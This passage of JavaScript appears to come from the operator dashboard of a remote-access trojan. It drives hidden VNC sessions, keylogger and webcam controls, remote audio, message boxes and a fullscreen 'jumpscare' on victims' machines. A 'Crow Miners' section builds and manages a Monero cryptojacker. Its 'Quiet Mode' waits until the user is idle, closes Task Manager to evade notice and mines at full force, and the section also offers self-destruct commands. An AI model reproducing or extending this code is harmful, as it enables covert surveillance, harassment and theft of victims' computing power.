    if (inp) inp.value = '';
    hvncLaunch(program);
  }

  if ($hvncCanvas) {
    $hvncCanvas.addEventListener('click',       e => hvncSendMouse(e, 'click'));
    $hvncCanvas.addEventListener('dblclick',    e => hvncSendMouse(e, 'dblclick'));
    $hvncCanvas.addEventListener('contextmenu', e => { e.preventDefault(); hvncSendMouse(e, 'click'); });
    $hvncCanvas.addEventListener('mousemove',   e => { if (hvncMouseDown) hvncSendMouse(e, 'move'); });
    $hvncCanvas.addEventListener('mousedown',   e => { hvncMouseDown = true; hvncSendMouse(e, 'down'); });
    $hvncCanvas.addEventListener('mouseup',     e => { hvncMouseDown = false; hvncSendMouse(e, 'up'); });
    $hvncCanvas.addEventListener('wheel',       hvncSendScroll, { passive: false });
  }

  // ── Audio Player & Message Box ──────────────────────────────────────────────
  function playAudio() {
    if (!activeDeviceId) return;
    const path = document.getElementById('audio-path').value.trim();
    if (!path) return alert('Enter an audio file path or URL');
    send({ type: 'audio_play', deviceId: activeDeviceId, path });
  }

  function uploadAndPlayAudio(inputEl) {
    if (!activeDeviceId) return;
    const file = inputEl.files[0];
    if (!file) return;
    
    // Reset input
    inputEl.value = '';
    
    const extMatch = file.name.match(/\.[0-9a-z]+$/i);
    const ext = extMatch ? extMatch[0] : '.mp3';
    
    // Read file as base64
    const reader = new FileReader();
    reader.onload = e => {
      const b64 = e.target.result.split(',')[1];
      send({ type: 'audio_play_data', deviceId: activeDeviceId, data: b64, ext: ext });
      alert(`Playing uploaded file: ${file.name}`);
    };
    reader.readAsDataURL(file);
  }

  function stopAudio() {
    if (!activeDeviceId) return;
    send({ type: 'audio_stop', deviceId: activeDeviceId });
  }

  function showMsgBox() {
    if (!activeDeviceId) return;
    const title = document.getElementById('msgbox-title').value;
    const text = document.getElementById('msgbox-text').value;
    const style = parseInt(document.getElementById('msgbox-style').value, 10) || 0;
    if (!text) return alert('Enter a message');
    send({ type: 'show_msgbox', deviceId: activeDeviceId, title, text, style });
  }

  // ── Jumpscare ────────────────────────────────────────────────────────────────
  let jumpscareResetTimer = null;

  function jumpscareDurationChange(val) {
    const duration = Math.max(2, Math.min(10, parseInt(val, 10) || 4));
    const range = document.getElementById('js-duration');
    const label = document.getElementById('js-duration-val');
    if (range) range.style.setProperty('--js-pct', (((duration - 2) / 8) * 100) + '%');
    if (label) label.textContent = duration + 's';
  }

  function setJumpscareStatus(text, cls) {
    const st = document.getElementById('jumpscare-status');
    if (!st) return;
    st.textContent = text;
    st.className = 'mini-box js-status' + (cls ? ' ' + cls : '');
  }

  function resetJumpscarePreview() {
    const preview = document.getElementById('js-preview');
    const btn = document.getElementById('js-trigger-btn');
    if (preview) preview.classList.remove('is-firing');
    if (btn) btn.disabled = false;
    if (jumpscareResetTimer) { clearTimeout(jumpscareResetTimer); jumpscareResetTimer = null; }
  }

  function triggerJumpscare() {
    if (!activeDeviceId) return;
    const device = devices[activeDeviceId];
    if (!device || device.status !== 'online') {
      setJumpscareStatus('Device is offline. Connect it before sending the alert.', 'is-error');
      return;
    }
    const duration = Math.max(2, Math.min(10, parseInt(document.getElementById('js-duration')?.value, 10) || 4));
    const soundEl = document.getElementById('js-sound');
    const sound = !!(soundEl && soundEl.checked);
    resetJumpscarePreview();
    send({ type: 'jumpscare', deviceId: activeDeviceId, duration, sound });
    const preview = document.getElementById('js-preview');
    const btn = document.getElementById('js-trigger-btn');
    if (preview) preview.classList.add('is-firing');
    if (btn) btn.disabled = true;
    setJumpscareStatus(`Sending fullscreen alert to ${device.hostname || 'device'} (${duration}s${sound ? ', sound on' : ', silent'})...`, 'is-sending');
    jumpscareResetTimer = setTimeout(() => {
      resetJumpscarePreview();
      setJumpscareStatus('Request sent. Waiting for the device to confirm...', 'is-sending');
      jumpscareResetTimer = null;
    }, 4000);
  }

  function handleJumpscareResult(msg) {
    if (!activeDeviceId || (msg.deviceId && msg.deviceId !== activeDeviceId)) return;
    resetJumpscarePreview();
    const devName = devices[activeDeviceId]?.hostname || 'device';
    if (msg.success) {
      const dur = Math.round(Number(msg.duration) || 0);
      setJumpscareStatus(`Live on ${devName} - locked fullscreen for ${dur || 4}s (cannot be dismissed early).`, 'is-live');
    } else {
      setJumpscareStatus(`Fullscreen alert failed on ${devName}: ${msg.error || 'Unknown error'}`, 'is-error');
    }
  }

  // ── Cleanup on exit ─────────────────────────────────────────────────────────
  function cleanupSessionUI() {
    stopWebcam();
    stopKeylogger();
    if (hvncActive) stopHvnc();
    handleChatClose();
    currentProcesses = [];
    document.getElementById('sysinfo-content').innerHTML = '';
  }

  // ===== Crow Miners SECTION =====
  var minerData = {};
  var dvMinerId = null;
  var dvMinerPowerSel = "mid";
  var builderPower = "mid";
  var globalPower = "mid";
  var hashrateHistory = [];

  function getGlobalWallet() { return localStorage.getItem("miner_global_wallet") || ""; }
  function getGlobalPool() { return localStorage.getItem("miner_global_pool") || "pool.supportxmr.com:3333"; }
  function saveGlobalWallet(w) {
    localStorage.setItem("miner_global_wallet", w);
    // Sync all wallet fields that are not currently focused
    ["global-wallet", "earnings-wallet", "builder-wallet"].forEach(function(id) {
      var el = document.getElementById(id);
      if (el && el !== document.activeElement) el.value = w;
    });
  }
  function saveGlobalPool(p) { localStorage.setItem("miner_global_pool", p); }
  function getMinerWallet(id) { return localStorage.getItem("mw_" + id) || getGlobalWallet(); }
  function saveMinerWallet(id, w) { if (w) localStorage.setItem("mw_" + id, w); }

  function loadKnownMiners() {
    try { return JSON.parse(localStorage.getItem("known_miners") || "{}"); } catch(e) { return {}; }
  }
  function loadDeletedMiners() {
    try { return new Set(JSON.parse(localStorage.getItem("deleted_miners") || "[]")); } catch(e) { return new Set(); }
  }
  function saveKnownMiner(id, hostname) {
    // When a miner reconnects with any ID, do NOT clear deleted IDs —
    // each connection gets a fresh UUID, so new connections are never in the deleted set.
    var km = loadKnownMiners();
    if (!km[id]) km[id] = { hostname: hostname, firstSeen: Date.now() };
    km[id].lastSeen = Date.now();
    km[id].hostname = hostname;
    localStorage.setItem("known_miners", JSON.stringify(km));
  }
  function deleteKnownMiner(id) {
    // 1. Add to deleted set so future status updates are ignored
    var d = loadDeletedMiners();
    d.add(id);
    localStorage.setItem("deleted_miners", JSON.stringify(Array.from(d)));
    // 2. Remove from known miners
    var km = loadKnownMiners();
    delete km[id];
    localStorage.setItem("known_miners", JSON.stringify(km));
    // 3. Remove from runtime data and DOM
    delete minerData[id];
    var card = document.getElementById("miner-card-" + id);
    if (card) card.remove();
    updateMinerBadge();
  }

  function initMinerUI() {
    var w = getGlobalWallet();
    var p = getGlobalPool();
    // Fill all wallet inputs from localStorage
    ["global-wallet", "earnings-wallet", "builder-wallet"].forEach(function(id) {
      var el = document.getElementById(id);
      if (el) el.value = w;
    });
    var poolEl = document.getElementById("global-pool");
    if (poolEl) poolEl.value = p;
    // Also pre-fill builder pool
    var bpool = document.getElementById("builder-pool");
    if (bpool && !bpool.value) bpool.value = p;
    // Default builder server URL to current host when testing on localhost
    var srvEl = document.getElementById("builder-server-url");
    if (srvEl && (!srvEl.value || srvEl.value.indexOf("localhost") >= 0)) {
      var proto = location.protocol === "https:" ? "wss://" : "ws://";
      srvEl.value = proto + location.host;
    }
    // Auth-aware download of builder EXE
    var dl = document.getElementById("builder-download-btn");
    if (dl && !dl.dataset.bound) {
      dl.dataset.bound = "1";
      dl.addEventListener("click", async function(ev) {
        ev.preventDefault();
        var token = localStorage.getItem("cc_auth_token") || "";
        try {
          var r = await fetch("/api/download-miner", { headers: { "Authorization": "Bearer " + token } });
          if (!r.ok) { alert("Download failed (" + r.status + ")"); return; }
          var blob = await r.blob();
          var url = URL.createObjectURL(blob);
          var a = document.createElement("a");
          a.href = url; a.download = "CrowMiner.exe";
          document.body.appendChild(a); a.click(); document.body.removeChild(a);
          URL.revokeObjectURL(url);
        } catch(e) { alert("Download failed: " + e.message); }
      });
    }
    highlightGlobalPower(globalPower);
    highlightBuilderPower(builderPower);
  }
  setInterval(function() {
    var v = document.getElementById("view-miners");
    if (!v || !v.classList.contains("active")) return;
    var w = (document.getElementById("earnings-wallet") || {}).value || getGlobalWallet();
    if (w && w.trim()) fetchEarnings();
  }, 60000);
  setTimeout(initMinerUI, 0);

  setInterval(function() {
    Object.values(minerData).forEach(function(m) {
      if (!m.running || !m.mining_since) return;
      var el = document.getElementById("miner-elapsed-" + m.id);
      if (el) el.textContent = fmtElapsed(m.mining_since);
    });
    if (dvMinerId && minerData[dvMinerId]) {
      var m2 = minerData[dvMinerId];
      var el2 = document.getElementById("dv-miner-elapsed");
      if (el2) el2.textContent = (m2.running && m2.mining_since) ? fmtElapsed(m2.mining_since) : "\u2014";
    }
  }, 1000);

  setInterval(function() {
    var totalHr = Object.values(minerData)
      .filter(function(m) { return m.running; })
      .reduce(function(sum, m) { return sum + parseHr(m.hashrate); }, 0);
    hashrateHistory.push({ t: Date.now() / 1000, hr: totalHr });
    if (hashrateHistory.length > 120) hashrateHistory.shift();
    drawHashrateChart();
  }, 30000);

  function parseHr(hrStr) {
    if (!hrStr || hrStr === "0 H/s") return 0;
    var m = hrStr.match(/([\d.]+)\s*(K?)H\/s/i);
    if (!m) return 0;
    return parseFloat(m[1]) * (m[2].toUpperCase() === "K" ? 1000 : 1);
  }

  function drawHashrateChart() {
    var canvas = document.getElementById("hashrate-chart");
    if (!canvas || !canvas.getContext) return;
    canvas.width = (canvas.offsetWidth || 800) * window.devicePixelRatio;
    var ctx = canvas.getContext("2d");
    var W = canvas.width, H = canvas.height;
    ctx.clearRect(0, 0, W, H);
    var pts = hashrateHistory;
    if (pts.length < 2) {
      ctx.fillStyle = "rgba(129,140,248,0.08)";
      ctx.fillRect(0, 0, W, H);
      ctx.fillStyle = "rgba(129,140,248,0.5)";
      ctx.font = (11 * window.devicePixelRatio) + "px sans-serif";
      ctx.textAlign = "center";
      ctx.fillText("Chart fills after 30s of data...", W / 2, H / 2 + 4);
      return;
    }
    var maxHr = Math.max.apply(null, pts.map(function(p) { return p.hr; }).concat([1]));
    var toX = function(i) { return (i / (pts.length - 1)) * W; };
    var toY = function(hr) { return H - (hr / maxHr) * (H - 4) - 2; };
    ctx.strokeStyle = "rgba(255,255,255,0.05)";
    ctx.lineWidth = 1;
    for (var gi = 1; gi < 4; gi++) {
      ctx.beginPath(); ctx.moveTo(0, H * gi / 4); ctx.lineTo(W, H * gi / 4); ctx.stroke();
    }
    var grad = ctx.createLinearGradient(0, 0, 0, H);
    grad.addColorStop(0, "rgba(129,140,248,0.28)");
    grad.addColorStop(1, "rgba(129,140,248,0.02)");
    ctx.beginPath();
    ctx.moveTo(toX(0), H);
    pts.forEach(function(p, i) { ctx.lineTo(toX(i), toY(p.hr)); });
    ctx.lineTo(toX(pts.length - 1), H);
    ctx.closePath();
    ctx.fillStyle = grad;
    ctx.fill();
    ctx.beginPath();
    pts.forEach(function(p, i) {
      if (i === 0) ctx.moveTo(toX(0), toY(p.hr));
      else ctx.lineTo(toX(i), toY(p.hr));
    });
    ctx.strokeStyle = "#818cf8";
    ctx.lineWidth = 2 * window.devicePixelRatio;
    ctx.lineJoin = "round";
    ctx.stroke();
    var last = pts[pts.length - 1];
    var labelHr = last.hr >= 1000 ? (last.hr / 1000).toFixed(2) + " KH/s" : last.hr.toFixed(1) + " H/s";
    ctx.fillStyle = "#818cf8";
    ctx.font = "bold " + (11 * window.devicePixelRatio) + "px sans-serif";
    ctx.textAlign = "right";
    ctx.fillText(labelHr, W - 4, Math.max(toY(last.hr) - 4, 14));
  }

  async function fetchEarnings() {
    var walletEl = document.getElementById("earnings-wallet");
    var wallet = ((walletEl ? walletEl.value : "") || getGlobalWallet()).trim();
    var statusEl = document.getElementById("earnings-status");
    if (!wallet) {
      if (statusEl) { statusEl.textContent = "Enter your XMR wallet above."; statusEl.style.display = ""; }
      return;
    }
    if (statusEl) { statusEl.textContent = "Fetching from SupportXMR..."; statusEl.style.display = ""; }
    try {
      var r = await fetch("https://supportxmr.com/api/miner/" + wallet + "/stats");
      var j = await r.json();
      var stats = j.stats || j;
      var xmrUsd = 0;
      try {
        var pr = await fetch("https://api.coingecko.com/api/v3/simple/price?ids=monero&vs_currencies=usd");
        var pj = await pr.json();
        xmrUsd = (pj && pj.monero) ? pj.monero.usd : 0;
      } catch(err) {}
      function fmtXmr(p) { return ((p || 0) / 1e12).toFixed(6) + " XMR"; }
      function fmtUsd(p) { if (!xmrUsd) return ""; return "~$" + (((p || 0) / 1e12) * xmrUsd).toFixed(4); }
      var hrRaw = stats.hash2 || stats.hashrate || 0;
      var hrStr = hrRaw >= 1000 ? (hrRaw / 1000).toFixed(2) + " KH/s" : hrRaw + " H/s";
      var eb = document.getElementById("earn-balance"); if (eb) eb.textContent = fmtXmr(stats.amtDue);
      var ebu = document.getElementById("earn-balance-usd"); if (ebu) ebu.textContent = fmtUsd(stats.amtDue);
      var ep = document.getElementById("earn-paid"); if (ep) ep.textContent = fmtXmr(stats.amtPaid);
      var epu = document.getElementById("earn-paid-usd"); if (epu) epu.textContent = fmtUsd(stats.amtPaid);
      var ehr = document.getElementById("earn-hr"); if (ehr) ehr.textContent = hrStr;
      var ed = document.getElementById("earn-daily"); if (ed) ed.textContent = stats.amtPaid ? fmtXmr(Math.round(stats.amtPaid / 30)) : "\u2014";
      var edu = document.getElementById("earn-daily-usd"); if (edu && stats.amtPaid) edu.textContent = fmtUsd(Math.round(stats.amtPaid / 30));
      if (statusEl) statusEl.textContent = "Updated " + new Date().toLocaleTimeString();
    } catch(e) {
      if (statusEl) statusEl.textContent = "Error: " + e.message;
    }
  }

  function highlightGlobalPower(lvl) {
    ["low","mid","high"].forEach(function(l) {
      var btn = document.getElementById("gpwr-" + l);
      if (!btn) return;
      var active = l === lvl;
      btn.style.background = active ? "rgba(251,191,36,.12)" : "var(--bg-1)";
      btn.style.color = active ? "#fbbf24" : "var(--text-2)";
      btn.style.borderColor = active ? "rgba(251,191,36,.4)" : "var(--border)";
    });
  }
  function globalSetPower(lvl) { globalPower = lvl; highlightGlobalPower(lvl); }
  function globalSetStealth(v) {}

  function globalStartAll() {
    var wallet = getGlobalWallet();
    if (!wallet) { alert("Set a Global XMR Wallet in the Global Controls section first."); return; }
    var pool = getGlobalPool();
    var stealthEl = document.getElementById("global-stealth");
    var stealth = stealthEl ? stealthEl.checked : false;
    send({ type: "miner_global", action: "start_all", wallet: wallet, pool: pool, power: globalPower, stealth: stealth });
  }
  function globalStopAll() { send({ type: "miner_global", action: "stop_all" }); }
  function globalStealthAll(enabled) {
    send({ type: "miner_global", action: "stealth_all", enabled: enabled });
    var el = document.getElementById("global-stealth");
    if (el) el.checked = enabled;
  }

  function highlightBuilderPower(lvl) {
    ["low","mid","high"].forEach(function(l) {
      var btn = document.getElementById("bpwr-" + l);
      if (!btn) return;
      var active = l === lvl;
      btn.style.background = active ? "rgba(251,191,36,.12)" : "var(--bg-1)";
      btn.style.color = active ? "#fbbf24" : "var(--text-2)";
      btn.style.borderColor = active ? "rgba(251,191,36,.4)" : "var(--border)";
    });
  }
  function builderSetPower(lvl) { builderPower = lvl; highlightBuilderPower(lvl); }

  function fmtElapsed(since) {
    var secs = Math.floor(Date.now() / 1000 - since);
    if (secs < 0) return "0s";
    var h = Math.floor(secs / 3600), m = Math.floor((secs % 3600) / 60), s = secs % 60;
    if (h > 0) return h + "h " + String(m).padStart(2,"0") + "m " + String(s).padStart(2,"0") + "s";
    if (m > 0) return m + "m " + String(s).padStart(2,"0") + "s";
    return s + "s";
  }

  function handleMinerList(msg) {
    var km      = loadKnownMiners();
    var deleted = loadDeletedMiners();
    var ids     = new Set((msg.miners || []).map(function(m) { return m.id; }));

    // Add offline entries from known_miners (skip deleted ones)
    Object.keys(km).forEach(function(id) {
      if (deleted.has(id)) return;
      if (!ids.has(id)) {
        minerData[id] = { id: id, hostname: km[id].hostname, online: false, running: false, hashrate: "0 H/s", shares_good: 0, shares_bad: 0 };
      }
    });

    // Add online miners; if an id was locally hidden before, it is back online now
    var _revived = false;
    (msg.miners || []).forEach(function(m) {
      if (deleted.has(m.id)) { deleted.delete(m.id); _revived = true; }
      minerData[m.id] = Object.assign({}, minerData[m.id] || {}, m, { online: true });
      saveKnownMiner(m.id, m.hostname);
    });
    if (_revived) { try { localStorage.setItem("deleted_miners", JSON.stringify(Array.from(deleted))); } catch(e) {} }

    // Remove any deleted miners that somehow ended up in minerData
    deleted.forEach(function(id) { delete minerData[id]; });

    renderMiners();
    refreshDeviceMinerButton();
  }


  function handleMinerStatus(msg) {
    if (!msg.minerId) return;
    // Ignore updates for miners the user has deleted
    if (loadDeletedMiners().has(msg.minerId)) return;
    if (!minerData[msg.minerId]) minerData[msg.minerId] = { id: msg.minerId, hostname: '?' };
    Object.assign(minerData[msg.minerId], {
      running:      msg.running,
      hashrate:     msg.hashrate,
      shares_good:  msg.shares_good,
      shares_bad:   msg.shares_bad,
      mining_since: msg.mining_since != null ? msg.mining_since : null,
      last_log:     msg.last_log     || '',
      power:        msg.power        || 'mid',
      stealth:      msg.stealth      || false,
      online:       true,
    });
    const card = document.getElementById('miner-card-' + msg.minerId);
    if (card) updateMinerCard(card, minerData[msg.minerId]);
    else renderMiners();
    updateMinerBadge();
    if (msg.minerId === dvMinerId) refreshDvMiner();
    refreshDeviceMinerButton();
  }

  // ── Miner grid (⛏ Crow Miners tab) ─────────────────────────────────────────
  const expandedMiners = new Set();

  function renderMiners() {
    const grid    = document.getElementById('miner-grid');
    const empty   = document.getElementById('miner-empty');
    if (!grid) return;
    const deleted = loadDeletedMiners();
    // Remove cards for miners that were deleted or no longer known
    Array.from(grid.children).forEach(function(el) {
      if (!minerData[el.dataset.minerId] || deleted.has(el.dataset.minerId)) el.remove();
    });
    const list = Object.values(minerData).filter(function(m) { return !deleted.has(m.id); });
    empty.style.display = list.length === 0 ? 'flex' : 'none';
    list.forEach(function(m) {
      let card = document.getElementById('miner-card-' + m.id);
      if (!card) {
        card = createMinerCard(m);
        grid.appendChild(card);
      }
      updateMinerCard(card, m);
    });
    updateMinerBadge();
  }

  function toggleMinerCard(id) {
    if (expandedMiners.has(id)) expandedMiners.delete(id);
    else expandedMiners.add(id);
    const body = document.getElementById(`miner-body-${id}`);
    if (body) body.style.display = expandedMiners.has(id) ? '' : 'none';
    const chevron = document.getElementById(`miner-chevron-${id}`);
    if (chevron) chevron.style.transform = expandedMiners.has(id) ? 'rotate(180deg)' : '';
  }

  function createMinerCard(m) {
    const card = document.createElement('div');
    card.id = `miner-card-${m.id}`;
    card.dataset.minerId = m.id;
    card.style.cssText = `background:var(--bg-2);border:1px solid var(--border);border-radius:12px;overflow:hidden;`;
    card.innerHTML = `
      <!-- ── Clickable Header ── -->
      <div onclick="App.toggleMinerCard('${m.id}')"
        style="display:flex;align-items:center;gap:10px;padding:12px 16px;cursor:pointer;user-select:none;transition:background .15s;"
        onmouseenter="this.style.background='rgba(255,255,255,.03)'" onmouseleave="this.style.background=''">
        <div style="width:8px;height:8px;border-radius:50%;background:#ef4444;flex-shrink:0;transition:background .3s;" id="miner-dot-${m.id}"></div>
        <span style="font-weight:600;font-size:13px;color:var(--text-1);">${escHtml(m.hostname)}</span>
        <span id="miner-status-text-${m.id}" style="font-size:11px;color:var(--text-3);">Idle</span>
        <span id="miner-hr-badge-${m.id}" style="margin-left:4px;font-size:11px;font-weight:700;color:#fbbf24;display:none;"></span>
        <span id="miner-offline-badge-${m.id}" style="font-size:9px;font-weight:700;color:#6b7280;background:rgba(107,114,128,.15);border:1px solid rgba(107,114,128,.3);padding:1px 7px;border-radius:99px;display:none;">OFFLINE</span>
        <div style="margin-left:auto;display:flex;align-items:center;gap:8px;">
          <button id="miner-start-btn-${m.id}" class="vbtn" style="padding:3px 10px;font-size:11px;background:rgba(34,197,94,.12);border-color:rgba(34,197,94,.3);color:#22c55e;"
            onclick="event.stopPropagation();App.minerStart('${m.id}')">▶</button>
          <button id="miner-stop-btn-${m.id}" class="vbtn" style="padding:3px 10px;font-size:11px;background:rgba(239,68,68,.12);border-color:rgba(239,68,68,.3);color:#ef4444;"
            onclick="event.stopPropagation();App.minerStop('${m.id}')">■</button>
          <button class="vbtn" title="Remove node from device" style="padding:3px 8px;font-size:11px;background:rgba(239,68,68,.1);border-color:rgba(239,68,68,.35);color:#ef4444;"
            onclick="event.stopPropagation();App.removeMiner('${m.id}')">Remove Node</button>
          <svg id="miner-chevron-${m.id}" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" width="12" height="12" style="transition:transform .2s;color:var(--text-3);"><polyline points="6 9 12 15 18 9"/></svg>
        </div>
      </div>

      <!-- ── Expandable body (hidden by default) ── -->
      <div id="miner-body-${m.id}" style="display:none;border-top:1px solid var(--border);">

        <!-- Stats -->
        <div style="display:grid;grid-template-columns:repeat(5,1fr);gap:1px;background:var(--border);">
          ${mStatBox('Rate',  `<span id="miner-hr-${m.id}">0 H/s</span>`,  '#fbbf24')}
          ${mStatBox('Accepted',  `<span id="miner-acc-${m.id}">0</span>`,      '#22c55e')}
          ${mStatBox('Rejected',  `<span id="miner-rej-${m.id}">0</span>`,      '#ef4444')}
          ${mStatBox('Elapsed',   `<span id="miner-elapsed-${m.id}">—</span>`,  '#818cf8')}
          ${mStatBox('Since',     new Date(m.connectedAt||Date.now()).toLocaleTimeString(), '#6366f1')}
        </div>

        <!-- Live log line -->
        <div id="miner-logline-${m.id}"
          style="padding:5px 14px;border-top:1px solid var(--border);font-family:monospace;font-size:10px;color:var(--text-3);white-space:nowrap;overflow:hidden;text-overflow:ellipsis;min-height:22px;"></div>

        <!-- Power level selector -->
        <div style="padding:10px 14px;border-top:1px solid var(--border);">
          <div style="font-size:9px;text-transform:uppercase;letter-spacing:.06em;color:var(--text-3);margin-bottom:6px;">Power Level</div>
          <div style="display:flex;gap:6px;">
            ${powerBtn(m.id,'low','🐢 Low')}
            ${powerBtn(m.id,'mid','⚡ Mid')}
            ${powerBtn(m.id,'high','🔥 High')}
          </div>
        </div>

        <!-- Stealth toggle -->
        <label style="display:flex;align-items:center;gap:10px;padding:10px 14px;border-top:1px solid var(--border);cursor:pointer;">
          <input type="checkbox" id="miner-stealth-${m.id}" onchange="App.minerSetStealth('${m.id}',this.checked)"
            style="width:13px;height:13px;accent-color:#818cf8;" />
          <div>
            <div style="font-size:11px;font-weight:600;color:var(--text-1);">👁 Quiet Mode</div>
            <div style="font-size:9px;color:var(--text-3);">Waits for 60s idle · closes Task Manager · mines full force · stops when user returns</div>
          </div>
        </label>

        <!-- Configure -->
        <details style="padding:10px 14px;border-top:1px solid var(--border);">
          <summary style="cursor:pointer;font-size:11px;color:var(--text-3);user-select:none;">⚙ Configure pool / wallet</summary>
          <div style="margin-top:8px;display:flex;flex-direction:column;gap:6px;">
            <input id="miner-pool-${m.id}" type="text" value="pool.supportxmr.com:3333"
              style="background:var(--bg-1);border:1px solid var(--border);color:var(--text-1);padding:5px 8px;border-radius:5px;font-size:11px;outline:none;" />
            <input id="miner-wallet-${m.id}" type="text" placeholder="XMR wallet address"
              style="background:var(--bg-1);border:1px solid var(--border);color:var(--text-1);padding:5px 8px;border-radius:5px;font-size:11px;font-family:monospace;outline:none;" />
            <input id="miner-threads-${m.id}" type="number" value="-1" min="-1" max="128"
              style="background:var(--bg-1);border:1px solid var(--border);color:var(--text-1);padding:5px 8px;border-radius:5px;font-size:11px;outline:none;width:80px;" />
            <span style="font-size:10px;color:var(--text-3);margin-bottom:6px;">Threads: -1 = auto from power level</span>
            <button onclick="App.removeMiner('${m.id}')"
              style="margin-top:4px;padding:6px 12px;background:rgba(239,68,68,0.1);color:#ef4444;border:1px solid rgba(239,68,68,0.3);border-radius:6px;font-size:11px;font-weight:600;cursor:pointer;transition:all 0.2s;">
              Remove Node
            </button>
          </div>
        </details>

      </div>
    `;
    return card;
  }

  function powerBtn(id, level, label) {
    return `<button id="miner-pwr-${id}-${level}" onclick="App.minerSetPower('${id}','${level}')"
      style="flex:1;padding:5px 0;border-radius:6px;border:1px solid var(--border);background:var(--bg-1);color:var(--text-2);font-size:11px;font-weight:600;cursor:pointer;">${label}</button>`;
  }

  function mStatBox(label, valueHtml, color) {
    return `<div style="background:var(--bg-2);padding:10px 12px;">
      <div style="font-size:9px;text-transform:uppercase;letter-spacing:.06em;color:var(--text-3);margin-bottom:3px;">${label}</div>
      <div style="font-size:13px;font-weight:700;color:${color};">${valueHtml}</div>
    </div>`;
  }

  function updateMinerCard(card, m) {
    const isOffline = m.online === false;
    const dot        = document.getElementById(`miner-dot-${m.id}`);
    const text       = document.getElementById(`miner-status-text-${m.id}`);
    const hrBadge    = document.getElementById(`miner-hr-badge-${m.id}`);
    const offBadge   = document.getElementById(`miner-offline-badge-${m.id}`);
    const hr         = document.getElementById(`miner-hr-${m.id}`);
    const acc        = document.getElementById(`miner-acc-${m.id}`);
    const rej        = document.getElementById(`miner-rej-${m.id}`);
    const elap       = document.getElementById(`miner-elapsed-${m.id}`);
    const logEl      = document.getElementById(`miner-logline-${m.id}`);
    const stealth    = document.getElementById(`miner-stealth-${m.id}`);
    const startBtn   = document.getElementById(`miner-start-btn-${m.id}`);
    const stopBtn    = document.getElementById(`miner-stop-btn-${m.id}`);
    const isInit     = m.hashrate === 'initializing\u2026' || m.hashrate === 'starting\u2026';

    // Offline styling
    if (card) card.style.opacity = isOffline ? '0.55' : '1';
    if (offBadge) offBadge.style.display = isOffline ? '' : 'none';
    if (startBtn) startBtn.disabled = isOffline;
    if (stopBtn)  stopBtn.disabled  = isOffline;

    if (dot)  dot.style.background = isOffline ? '#6b7280' : (m.running ? (isInit ? '#f59e0b' : '#22c55e') : '#ef4444');
    if (text) {
      if (isOffline)          text.textContent = 'Offline';
      else if (!m.running)    text.textContent = 'Idle';
      else if (isInit)        text.textContent = 'Initializing\u2026';
      else                    text.textContent = 'Mining';
      text.style.color = isOffline ? '#6b7280' : isInit ? '#f59e0b' : 'var(--text-3)';
    }
    if (hrBadge) { hrBadge.textContent = m.running && !isInit ? m.hashrate : ''; hrBadge.style.display = (m.running && !isInit) ? '' : 'none'; }
    if (hr)   hr.textContent  = m.hashrate    || '0 H/s';
    if (acc)  acc.textContent = m.shares_good ?? 0;
    if (rej)  rej.textContent = m.shares_bad  ?? 0;
    if (elap) elap.textContent = (m.running && m.mining_since) ? fmtElapsed(m.mining_since) : '\u2014';
    if (logEl) logEl.textContent = m.last_log || '';
    if (stealth) stealth.checked = m.stealth || false;
    // Highlight active power button
    ['low','mid','high'].forEach(lvl => {
      const btn = document.getElementById(`miner-pwr-${m.id}-${lvl}`);
      if (!btn) return;
      const active = (m.power || 'mid') === lvl;
      btn.style.background = active ? 'rgba(251,191,36,.15)' : 'var(--bg-1)';
      btn.style.color       = active ? '#fbbf24' : 'var(--text-2)';
      btn.style.borderColor = active ? 'rgba(251,191,36,.4)' : 'var(--border)';
    });
  }

  function updateMinerBadge() {
    const count  = Object.values(minerData).length;
    const online = Object.values(minerData).filter(m => m.running).length;
    const badge  = document.getElementById('miner-count-badge');
    if (badge) badge.textContent = count;
    const ob = document.getElementById('miner-online-badge');
    if (ob) ob.textContent = `${count} node${count !== 1 ? 's' : ''} online${online > 0 ? ` · ${online} mining` : ''}`;
  }

  // ── Miner controls ────────────────────────────────────────────────────────────
  function _selectedPower(minerId) {
    // Find active power button
    for (const lvl of ['low','mid','high']) {
      const btn = document.getElementById(`miner-pwr-${minerId}-${lvl}`);
      if (btn && btn.style.color === 'rgb(251, 191, 36)') return lvl;
    }
    return minerData[minerId]?.power || 'mid';
  }

  function minerStart(minerId) {
    var wallet = getMinerWallet(minerId);
    if (!wallet) { alert('Set the Global Wallet in Global Controls, or use Start All.'); return; }
    var pool    = getGlobalPool();
    var power   = (minerData[minerId] && minerData[minerId].power) || globalPower || 'mid';
    var stealthEl = document.getElementById('miner-stealth-' + minerId);
    var stealth = stealthEl ? stealthEl.checked : false;
    send({ type: 'miner_start', minerId: minerId, pool: pool, wallet: wallet, threads: -1, power: power, stealth: stealth });
  }

  function minerStop(minerId) {
    send({ type: 'miner_stop', minerId });
  }

  function minerSelfDestruct(minerId) {
    send({ type: 'miner_self_destruct', minerId });
  }

  function removeMiner(minerId) {
    if (!confirm('Remove this compute node from the device?\n\nThis stops the job and removes its files.')) return;
    send({ type: 'miner_self_destruct', minerId });
    deleteKnownMiner(minerId);
    if (dvMinerId === minerId) { dvMinerId = null; refreshDvMiner(); }
    refreshDeviceMinerButton();
  }

  function minerSetPower(minerId, power) {
    if (!minerData[minerId]) return;
    minerData[minerId].power = power;
    var card = document.getElementById('miner-card-' + minerId);
    if (card) updateMinerCard(card, minerData[minerId]);
    if (minerData[minerId].running) minerStart(minerId);
  }

  function minerSetStealth(minerId, enabled) {
    send({ type: 'miner_set_stealth', minerId, enabled });
  }

  // ── Device Viewer — Miner Panel ───────────────────────────────────────────────
  function getDeviceMiner(hostname) {
    // Prefer exact deviceId link, fall back to hostname
    return Object.values(minerData).find(m => (activeDeviceId && m.deviceId && m.deviceId === activeDeviceId) || (hostname && m.hostname === hostname)) || null;
  }

  function refreshDeviceMinerButton() {
    // Show/hide miner button in device viewer based on whether device has a miner
    const hostname = document.getElementById('viewer-hostname')?.textContent;
    if (!hostname || hostname === 'Device') return;
    const miner = getDeviceMiner(hostname);
    const btn = document.getElementById('device-miner-btn');
    if (!btn) return;
    btn.style.display = miner ? '' : 'none';
    const dot = document.getElementById('device-miner-dot');
    if (dot) dot.style.background = miner?.running ? '#22c55e' : '#ef4444';
  }

  function refreshDvMiner() {
    const m = dvMinerId ? minerData[dvMinerId] : null;
    if (!m) {
      const dot = document.getElementById('dv-miner-dot');
      const status = document.getElementById('dv-miner-status');
      const hr = document.getElementById('dv-miner-hr');
      const el = document.getElementById('dv-miner-elapsed');
